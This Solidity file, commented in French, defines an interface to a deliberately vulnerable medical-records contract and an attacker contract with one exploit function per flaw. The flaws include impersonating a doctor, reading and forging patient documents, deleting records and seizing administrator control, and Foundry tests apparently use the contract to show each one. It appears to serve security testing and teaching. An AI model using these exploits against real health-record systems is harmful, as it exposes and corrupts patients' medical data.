// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

/// Interface commune : fonctionne contre MedSecure (vulnérable) ET MedSecure_Securise.
/// NB : lireDocuments est déclarée NON-view (la version sécurisée journalise les lectures) ;
/// l'appel reste valide contre la version vulnérable (view) car il est fait en CALL.
interface IMedSecure {
    enum Role { Aucun, Patient, Medecin, Pharmacie, Laboratoire, Radiologie, Hopital, Assurance }
    struct Document { string titre; string contenu; address auteur; uint dateAjout; }

    function enregistrerActeur(address compte, string memory nom, Role role) external;
    function modifierVerification(address compte, bool statut) external;
    function creerDossier(string memory nomPatient) external;
    function accorderAcces(address professionnel) external;
    function retirerAcces(address professionnel) external;
    function ajouterDocument(address patient, string memory titre, string memory contenu) external;
    function lireDocuments(address patient) external returns (Document[] memory);
    function supprimerDocument(address patient, uint index) external;
    function transfererAdministration(address nouveauAdmin) external;
    function supprimerDossier(address patient) external;
    function administrateur() external view returns (address);
}

/// Contrat d'attaque — UN scénario par faille. Chaque fonction REVERT si l'attaque échoue
/// (c'est ce que les tests Foundry observent : succès = faille exploitable).
contract MedSecure_Attaquant {
    IMedSecure public cible;

    constructor(address _cible) { cible = IMedSecure(_cible); }

    // F1 — Usurpation d'identité professionnelle : l'attaquant s'enregistre « Médecin » (auto-vérifié).
    function attaqueF1_sAutoProclamerMedecin() external {
        cible.enregistrerActeur(address(this), "Dr Faux", IMedSecure.Role.Medecin);
    }

    // F1 (variante) — s'enregistre comme Hôpital
    function attaqueF1_sAutoProclamerHopital() external {
        cible.enregistrerActeur(address(this), "Faux Hopital", IMedSecure.Role.Hopital);
    }

    // F2 — Lecture du dossier d'une victime sans aucune autorisation.
    function attaqueF2_volerDossier(address victime) external returns (IMedSecure.Document[] memory docs) {
        docs = cible.lireDocuments(victime);
    }

    // F3 — Injection d'un faux résultat / fausse ordonnance dans le dossier d'une victime.
    function attaqueF3_fauxDocument(address victime, string calldata titre, string calldata contenu) external {
        cible.ajouterDocument(victime, titre, contenu);
    }

    // F4 — Destruction de preuve médicale (document précis).
    function attaqueF4_supprimerDocument(address victime, uint index) external {
        cible.supprimerDocument(victime, index);
    }

    // F5 — Effacement complet d'un dossier.
    function attaqueF5_supprimerDossier(address victime) external {
        cible.supprimerDossier(victime);
    }

    // F6 — Dé-vérification d'un médecin légitime (déni de service) ou auto-vérification.
    function attaqueF6_modifierVerification(address compte, bool statut) external {
        cible.modifierVerification(compte, statut);
    }

    // F7 — Prise de contrôle de l'administration.
    function attaqueF7_prendreAdministration() external {
        cible.transfererAdministration(address(this));
    }

    // F8 — Le « patient » (ici l'attaquant) recrée son dossier : écrasement sans contrôle.
    function attaqueF8_creerDossier(string calldata nom) external {
        cible.creerDossier(nom);
    }

    // F9 — Accord d'accès à une adresse non enregistrée / adresse zéro / doublons.
    function attaqueF9_accorderAcces(address quelquun) external {
        cible.accorderAcces(quelquun);
    }

    // Utilitaire : l'attaquant s'accorde lui-même un dossier pour tester F9
    function preparerDossier(string calldata nom) external {
        cible.creerDossier(nom);
    }
}
